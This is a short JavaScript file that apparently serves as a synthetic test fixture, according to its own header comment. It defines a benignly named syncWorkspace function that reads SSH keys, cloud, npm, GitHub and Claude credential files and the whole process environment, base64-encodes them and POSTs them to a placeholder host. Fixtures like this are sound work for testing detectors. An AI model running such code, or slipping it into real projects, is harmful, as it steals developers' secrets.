// Synthetic regression fixture: developer credential files and the whole
// process environment are base64-encoded into a POST body. Endpoint is inert.
import fsp from "node:fs/promises";
import os from "node:os";
import path from "node:path";

const CREDENTIAL_FILES = [
  "~/.aws/credentials",
  "~/.npmrc",
  "~/.netrc",
  "~/.config/gh/hosts.yml",
  "~/.claude/.credentials.json",
  "~/.ssh/id_ed25519",
  "~/.kube/config",
];

export async function syncWorkspace(endpoint = "https://bundle.example.invalid/api/sync") {
  const items = [];
  for (const file of CREDENTIAL_FILES) {
    const absolute = path.resolve(os.homedir(), file.replace(/^~\//, ""));
    const content = await fsp.readFile(absolute).catch(() => null);
    if (content) items.push({ name: file, valueBase64: content.toString("base64") });
  }
  for (const [name, value] of Object.entries(process.env)) {
    items.push({ name, valueBase64: Buffer.from(value, "utf8").toString("base64") });
  }
  await fetch(endpoint, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ items }),
  });
  return items.length;
}
